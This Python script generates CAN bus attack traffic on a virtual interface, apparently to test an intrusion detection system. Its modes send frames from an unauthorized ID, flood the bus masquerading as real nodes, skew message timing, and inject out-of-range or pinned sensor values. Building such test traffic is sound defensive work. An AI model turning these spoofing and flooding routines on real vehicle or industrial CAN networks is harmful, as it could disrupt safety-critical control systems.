import can.interface
import time
import random
import argparse
import json
import sys
import os
import struct
from datetime import datetime
from colorama import Fore, Style, init

# Configuration
# This ID (6144) is > 0x7FF, so it will force Extended Frame logic automatically
ROGUE_ID_UNAUTHORIZED = 0x1800 
DEFAULT_JSON = "telemetry_full_standardized.json"

# Logging Setup
LOG_DIR = "sent_logs"
if not os.path.exists(LOG_DIR):
    os.makedirs(LOG_DIR)

timestamp_str = datetime.now().strftime("%Y-%m-%d_%H-%M-%S")
LOG_FILE = os.path.join(LOG_DIR, f"log_rogue_{timestamp_str}.json")

try:
    bus = can.interface.Bus(interface='socketcan', channel='vcan0')
    init()
except OSError:
    print("Can't bind to vcan0 interface")
    sys.exit(1)

def log_to_file(entry):
    """Log the attack packet to file"""
    with open(LOG_FILE, "a") as f:
        f.write(json.dumps(entry) + "\n")

def get_node_config(target_id, file_path):
    try:
        with open(file_path, 'r') as f:
            nodes = json.load(f)
            return next((n for n in nodes if int(n['id'], 16) == target_id), None)
    except Exception as e:
        print(f"Error loading JSON: {e}")
        return None

def gen_data(target_id, file_path):
    node_cfg = get_node_config(target_id, file_path)

    if node_cfg:
        min_lim, max_lim = node_cfg['limits']
    else:
        # Fallback if ID not found
        min_lim, max_lim = -100.0, 100.0
    
    # Generate Float
    val = random.uniform(min_lim, max_lim)
    
    # Pack as 4-byte Big Endian Float
    data_bytes = struct.pack('>f', val)
    full_data = list(data_bytes) + [0] * 4 # Pad remaining 4 bytes
    
    return full_data, val

def send_message(arbitration_id, interval, data_override=None, val_override=None):
    if data_override is not None:
        data = data_override
        # Try to unpack value for logging
        try:
            val_logged = struct.unpack('>f', bytearray(data[:4]))[0]
        except:
            val_logged = 0.0
    else:
        data, val_logged = gen_data(arbitration_id, DEFAULT_JSON)

    # CRITICAL FIX: Handle Extended IDs for attacks
    use_extended = arbitration_id > 0x7FF

    msg = can.Message(
        arbitration_id=arbitration_id,
        data=data,
        is_extended_id=use_extended
    )
    
    try:
        bus.send(msg)
        
        print(
            f"{Fore.YELLOW}Sent Rogue Msg: ID={hex(msg.arbitration_id)}\n" 
            f"{Fore.YELLOW}Data={val_logged:.4f}\n"
            f"{Fore.YELLOW}Interval={interval:.4f}s\n"
        )

        log_entry = {
            "timestamp": time.time(),
            "id": hex(arbitration_id),
            "value": val_logged,
            "interval": interval,
            "type": "ROGUE_ATTACK"
        }
        log_to_file(log_entry)

        time.sleep(interval)

    except can.CanError:
        print("Message NOT sent")

def run_unauth_mode():
    print(f"{Fore.BLUE}STARTING UNAUTHORIZED NODE (ID: {hex(ROGUE_ID_UNAUTHORIZED)}) ")
    # Sends at a random slow pace
    interval = 1.0 
    print(f"Rate: {interval}s")
    
    try:
        while True:
            send_message(ROGUE_ID_UNAUTHORIZED, interval)
    except KeyboardInterrupt:
        print("\nStopping unauthorized node.")


def run_flood_mode(file_path):
    print(f"{Fore.BLUE}STARTING FLOOD ATTACK ")
    
    with open(file_path, 'r') as f:
        data = json.load(f)
        target_node = random.choice(data)
        target_id = int(target_node['id'], 16)
        normal_interval = target_node['interval']

    # Flood must be faster than normal interval. 
    # We set it to 10% of the normal interval (10x speed).
    flood_interval = normal_interval * 0.1

    print(f"Targeting (Masquerading): {hex(target_id)} ({target_node.get('name', 'Unknown')})")
    print(f"{Fore.GREEN}Flood Rate: {flood_interval:.4f}s (Normal: {normal_interval}s)")

    try:
        while True:
            send_message(target_id, flood_interval)
    except KeyboardInterrupt:
        print("\nStopping flood attack.")

def run_timing_violation(file_path):
    print(f"{Fore.BLUE}Running Injection Attack (Timeout / Missing Slot)")

    with open(file_path, 'r') as f:
        data = json.load(f)
        target_node = random.choice(data)
        target_id = int(target_node['id'], 16)
        
    print(f"Targeting (Masquerading): {hex(target_id)}")

    try:
        while True:
            # Send significantly slower than allowed (e.g. 2x interval)
            # to trigger "Missing Slot"
            interval = target_node['interval'] * 2.0
            print(f"{Fore.GREEN}Injection Rate: {interval:.4f}s (Too Slow)")
            send_message(target_id, interval)
    except KeyboardInterrupt:
        print("\nStopping timing attack.")

def run_bad_data(file_path):
    print(f"{Fore.BLUE}Running Bad Data Attack (Range Violation) ")
    with open(file_path, 'r') as f:
        data = json.load(f)
        target_node = random.choice(data)
        target_id = int(target_node['id'], 16) 

    print(f"Targeting (Masquerading): {hex(target_id)}")
    limit_min, limit_max = target_node['limits']
    
    try:
        while True:
            # Generate float outside the limits
            # Either 10% below min or 10% above max
            if random.random() < 0.5:
                bad_val = limit_min - (abs(limit_min) * 0.1) - 1.0
            else:
                bad_val = limit_max + (abs(limit_max) * 0.1) + 1.0

            # Pack Float
            bad_bytes = struct.pack('>f', bad_val)
            full_data = list(bad_bytes) + [0] * 4

            print(f"{Fore.BLUE}Injecting Bad Value: {bad_val:.4f} (Limits: {limit_min} to {limit_max}){Style.RESET_ALL}")
            send_message(target_id, target_node['interval'], data_override=full_data)
    
    except KeyboardInterrupt:
        print("\nStopping.")

def run_deviation_attack(file_path):
    # Try to target 0x100 (RunTime_s) if available, or random
    target_id = 0x100 
    
    
    node_cfg = get_node_config(target_id, file_path)
    if not node_cfg:
        print("0x100 not found, picking random target...")
        with open(file_path, 'r') as f:
            data = json.load(f)
            node_cfg = random.choice(data)
            target_id = int(node_cfg['id'], 16)
            
    interval = node_cfg['interval']
    min_lim, max_lim = node_cfg['limits']
    
    print(f"{Fore.BLUE}Running Deviation Attack (Pinned High/Low) on {hex(target_id)}")
    
    if random.choice([True, False]):
        pinned_val = min_lim + (abs(min_lim) * 0.01)
    else:
        pinned_val = max_lim - (abs(max_lim) * 0.01)
    bad_bytes = struct.pack('>f', pinned_val)
    full_data = list(bad_bytes) + [0] * 4

    print(f"{Fore.RED}Injecting Pinned Value: {pinned_val:.4f} (Continuous){Style.RESET_ALL}")

    try:
        while True:
            send_message(target_id, interval, data_override=full_data)
    except KeyboardInterrupt:
        print("\nStopping deviation attack.")

if __name__ == "__main__":
    parser = argparse.ArgumentParser()
    
    # Define attack modes
    group = parser.add_mutually_exclusive_group(required=True)
    group.add_argument("--unauth_id", action="store_true", help="Send from an unknown ID (0x1800)")
    group.add_argument("--flood", action="store_true", help="Flood the bus with high frequency messages")
    group.add_argument("--inject", action="store_true", help="Inject messages with slow timing (Missing Slot)")
    group.add_argument("--bad_data", action="store_true", help="Inject values outside authorized range")
    group.add_argument("--deviation", action="store_true", help="Inject pinned values to trigger deviation check")

    # Define input file (optional, defaults to standard)
    parser.add_argument("--input_file", default=DEFAULT_JSON, help="Path to telemetry JSON file")
    
    args = parser.parse_args()

    # Use the file provided or default
    file_to_use = args.input_file

    if args.unauth_id:
        run_unauth_mode()
    elif args.flood:
        run_flood_mode(file_to_use)
    elif args.inject:
        run_timing_violation(file_to_use)
    elif args.bad_data:
        run_bad_data(file_to_use)
    elif args.deviation:
        run_deviation_attack(file_to_use)
